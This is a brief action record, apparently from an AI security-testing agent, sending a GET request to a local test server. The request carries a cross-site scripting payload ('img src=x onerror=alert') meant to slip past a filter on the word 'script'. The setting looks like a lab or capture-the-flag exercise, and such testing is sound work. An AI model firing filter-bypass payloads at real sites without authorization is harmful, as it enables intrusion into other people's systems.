# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 img onerror 绕过 script 关键字过滤，观察是否原样反射","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":8192,"method":"GET","query":{"name":"\u003cimg src=x onerror=alert('XSS')\u003e"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32923/page"},"identifier":"img_onerror_bypass_test"}
```

